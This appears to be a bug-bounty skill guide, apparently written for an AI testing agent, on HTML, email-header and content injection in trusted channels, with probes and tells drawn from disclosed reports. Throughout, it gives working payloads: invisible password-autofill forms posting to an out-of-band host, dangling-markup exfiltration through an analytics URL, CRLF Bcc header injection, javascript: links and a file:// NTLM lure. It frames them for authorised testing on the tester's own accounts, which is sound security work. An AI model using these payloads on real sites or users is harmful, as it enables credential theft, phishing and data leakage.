---
name: html_and_email_injection
description: HTML injection where script cannot run but trust can — emails, invoices, packing slips, notifications, admin views, PDFs — plus email header/SMTP injection and content spoofing in trusted channels, escalated to credential theft or worse
---

# HTML, Email and Content Injection

HTML injection without script execution pays when it lands **in a channel the
victim trusts**: a transactional email from the real domain, an invoice, a
printed packing slip, an admin dashboard, a PDF the company generates. The
disclosed reports that paid turned injected markup into something concrete —
stolen saved passwords, a changed shipping address on a printed slip, a
convincing request from the real sender. A bare `<h1>` in a search page does
not pay.

## Attack surface

| Sink | Typical injection point |
|---|---|
| Transactional email (invites, share notifications, receipts, password reset) | your display name, organisation name, invite message, comment, product name |
| Generated documents (invoices, packing slips, reports, PDFs) | memo fields, addresses, email address, order notes |
| Admin and support views | profile fields, ticket text, email shown in confirmation dialogs |
| Push/desktop notifications, chat previews | file names, message titles |
| SMTP configuration fields (integrations, self-hosted settings) | host, username, password — newline injection into the mail or config stream |
| Email addresses themselves | `"<b>x</b>"@example.com`, `%0d%0a` in the address |

## Detection — probe and signal

| Probe | Vulnerable signal |
|---|---|
| `<b>bz</b><a href=https://example.org>bz</a>` in a field that is emailed | the received email renders bold text and a live link |
| `<img src=https://YOUR-OOB/i>` in the same field | your OOB server logs a fetch when the email/document is opened (shows rendering, reveals client IP/UA) |
| `<form action=https://YOUR-OOB><input name=u><input type=password name=p>` in a rendered view | browser password manager autofills the injected form (the Stripe memo pattern) |
| Field value with `%0d%0aBcc: you@yours` or a raw newline | extra header honoured: you receive a copy, or the subject/body changes |
| Newline in SMTP/config settings | a later setting is overridden (in one disclosed case, renderer arguments → RCE) |
| Markup in an address on a packing slip / PDF | layout control: hide the real address, add instructions |

Use your own accounts as both sender and recipient; send to addresses you control.
`YOUR-OOB` is an interactsh host (`interactsh-client -v`). Read what arrived with
`read_mail` (the research mailbox and its `+tag` aliases), and look at the raw
HTML part, not a rendered preview: the template may escape in the preview and
not in the sent mail.

## Proof standard

- The rendered result in the real channel: the received email (headers showing
  the genuine sender domain), the generated PDF, the admin view — screenshot
  plus the raw source.
- One concrete abuse demonstrated on your own accounts: autofilled credentials
  sent to your OOB host, a forged instruction on a document, an extra recipient.
- Note what was filtered (`<script>`, `<form>`?) — it shapes severity.

## Anti-patterns

- Reflected HTML on a page with no trust value ("I can add a heading").
- Sending crafted emails to real third parties.
- Calling it XSS when no script runs; say HTML injection and show the real abuse.
- Email spoofing of the domain via missing SPF/DMARC alone — out of scope almost everywhere.

## Tells from disclosed reports
- **Signup, trial, newsletter and contact forms are the commonest email sink.** First/last name, company name or "message" is echoed into a welcome/confirmation email sent to any address you type in the form, no account needed on the victim side. Seen in ~25 reports (Acronis #1536899, CS.Money #1108504 $300, Qualified via HackerOne #1581499 $500, PortSwigger #3556892 $200, Rocket.Chat #833470, Mattermost invite message #1443567). Test the unauthenticated forms first.
- **Know the email pipeline's filter before writing the payload.** One pipeline stripped `<img>` but kept `<a style=...>`, so the working phish was a styled button link (Essity #3802451); another kept `"><img src=x><a href=...>` untouched (Acronis). Probe `<b>`, `<a>`, `<img>`, `<style>`, `<form>` separately and report which survive.
- **A `+tag` in your own email address can carry markup.** Changing the account email to `user+<h1>2@mail.com` rendered the tag in the password-reset mail (Grammarly #404864). Worth trying anywhere the address, not just the name, is echoed (also `"><img src=...>"@x.y` as a quoted local part, Rocket.Chat #833470).
- **Raw send-an-email endpoints exist.** A client-side template posts `to/from/subject/text` to a public API and the server sends it as is, giving fully forged mail from the real domain (DoD #1067276; Informatica kb `EmailExtended.aspx` #139402 with `docid` invalid). Look in the JS for the email-building code and replay it with your own values, to your own mailbox.
- **Staff-facing views fire blind.** `<img src="https://OOB/">` in support-form fields hit the support panel and leaked admin IPs and user agents (Weblate #634312); HTML in a live-chat message rendered for the support agent (LinkedIn #3079966); an unconfirmed email containing markup showed in the GitLab admin "confirm user" modal (#1935628, $1,060). Treat an OOB hit from an unexpected IP as proof of an internal viewer.
- **A form hijack in a billing/admin page beats a link.** Stripe's invoice memo accepted `<form action=//OOB><input name=u style=opacity:0><input type=password name=p style=opacity:0><input type=submit value="Load more content">`; the browser autofilled the invisible fields and the click sent them out (#1257767, $500). Same idea with CSS on Shopify packing slips: an injected email field rewrote item lines on the printed slip (#1087122, $900).
- **`<a>` and `<form>` in a CSP-protected page are still worth reporting.** Firefox Accounts reflected `flowId` into HTML under a strict CSP; the paid report ($1,000, #1880896) used `<meta http-equiv=refresh>` for redirect and an injected download-lure `<h1><a href>` for UI redressing instead of script.
- **Dangling `<img src='` exfil through an allowlisted analytics host.** If CSP `img-src` allows `www.google-analytics.com`, an unclosed `<img src='https://www.google-analytics.com/collect?v=1&tid=<your UA>&t=event&ea=` ships the next chunk of page HTML (CSRF token, private text) into your own GA account (HackerOne #199779, Liberapay #360864). Needs a later `'` in the page; H1's unescaped single quote in report text made it viable (#110578, $500). Details in `dangling_markup`.
- **DOMPurify keeps `data-*`; the app's own JS turns them into actions.** GitLab's Jupyter notebook and Jira-issue-title injections used a surviving `data-dismiss-endpoint` plus a `.js-close` button to fire an arbitrary POST as the viewing admin (#1409788, #1533976, both high); a `<base href>` that survived let relative chunk URLs load from the attacker (#1481207). When script is stripped, grep the app bundle for `dataset.` handlers and delegated click listeners.
- **Mail clients and webmail have their own sanitizer gaps.** Roundcube/Nextcloud Mail: an unquoted `<body background="data:image/png,x);background:url(//OOB)">` broke out of the `url()` and loaded remote content with "block remote images" on (#3590583); `position: fixed !important` slipped past the fixed-to-absolute rewrite for a full-viewport fake login (#3590586); `srcset`, `<!DOCTYPE html SYSTEM "https://OOB">`, `manifest=` and `profile=` attributes bypassed Basecamp Hey's tracker blocker ($1,000, #1021885); non-http schemes (`ftp:`) and relative `src` skipped Nextcloud's image proxy (#175085).
- **Remote config/spec loaders render attacker HTML.** Swagger UI with `?config=https://attacker/x.json` (or `?url=`) showed a fake login form on the target's domain (Ionity #2534300). Also try the same on any docs/viewer page that takes a URL.
- **Non-browser renderers matter too.** Burp's Swing `HTMLEditorKit` fetched an injected `<img src=file://ATTACKER/share/x>` and sent NTLM to the attacker (PortSwigger #3972558, $1,000); Monero GUI rendered address-book descriptions as rich text in the send-confirmation dialog (#3679471); Brave Android article mode built HTML by string concatenation (#176065). Check desktop/mobile clients that render server-supplied strings.
- **Error-page "text injection" pays little.** Reflecting a path or `?error=` string on a 404/403 page got $100-$200 on Slack/Basecamp in 2014-2021 and zero almost everywhere else; don't spend time on it unless the text can carry a link or form on a trusted action page (external-link warning, invite, payment confirmation).
- **MathML in Firefox is a script path some filters miss.** `<math href="javascript:alert(1)">x</math>` and `<maction xlink:href=javascript:...>` stored in a title/profile field (X/MoPub #502926).
